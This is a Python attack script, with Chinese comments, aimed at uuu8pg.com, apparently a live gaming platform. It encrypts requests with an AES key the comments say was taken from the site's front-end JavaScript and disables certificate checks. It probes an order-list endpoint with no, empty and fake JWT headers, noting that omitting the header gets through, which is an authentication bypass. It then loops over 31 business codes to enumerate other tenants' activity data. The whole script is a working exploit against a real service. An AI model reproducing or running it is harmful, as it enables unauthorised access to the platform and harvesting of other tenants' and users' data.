# AES-256-GCM 信封 + 头集构造（uuu8pg 系列）
import base64, json, os, requests, urllib3
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
urllib3.disable_warnings()
KEY=b"key396kjjfkdsflahdf9829uihha62hu"   # 从前端 app.js 提取
BASE="https://uuu8pg.com"
def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
def b64ud(s):
    s=s.replace("-","+").replace("_","/"); s+="="*(-len(s)%4); return base64.b64decode(s)
def enc(o):
    iv=os.urandom(12); return b64u(iv+AESGCM(KEY).encrypt(iv, json.dumps(o,separators=(",",":")).encode(), None))
def dec(s):
    r=b64ud(s); return json.loads(AESGCM(KEY).decrypt(r[:12], r[12:], None))
def hdr(bc="30001002", jwt=None):
    h={"Content-Type":"application/json","origin":BASE,"referer":BASE+"/","version":"1.0.0","source":"h5",
       "business":"uuu8pg","timezone":"Asia/Shanghai","business_code":bc,"language":"zh-CN",
       "content_language":"zh-CN","device_id":"0f9c2b7a1c0d4e5f8a9b0c1d2e3f4a5b"}
    if jwt is not None: h["authorization_jwt"]=jwt   # 关键：None=不发头（命中通道）；""=空串；"a.b.c"=被拒
    return h
def call(path, obj=None, bc="30001002", jwt=None):
    r=requests.post(BASE+path, data=json.dumps({"aes_data":enc(obj or {})}), headers=hdr(bc,jwt), timeout=20, verify=False)
    j=r.json(); out={"status":r.status_code,"code":j.get("code"),"msg":j.get("message")}
    if isinstance(j.get("data"),dict) and "aes_data" in j["data"]:
        try: out["dec"]=dec(j["data"]["aes_data"])
        except Exception as e: out["dec_err"]=str(e)
    return out

# 三态鉴权判据
for name,j in [("NO-HEADER",None),("EMPTY",""),("FAKE","a.b.c")]:
    print(name, call("/game-api-mic/api/v1/gameOrder/getPlatformGameOrderList",{"page":1,"pageSize":10},jwt=j))

# 只读面批量（跨租户 + 规模 + 流水）
import time
for bc in [f"30001{i:03d}" for i in range(0,31)]:
    r=call("/active-api/v1/active/list",{},bc=bc)
    n=len((r.get("dec") or {}).get("list") or [])
    if n: print("tenant",bc,"activities",n)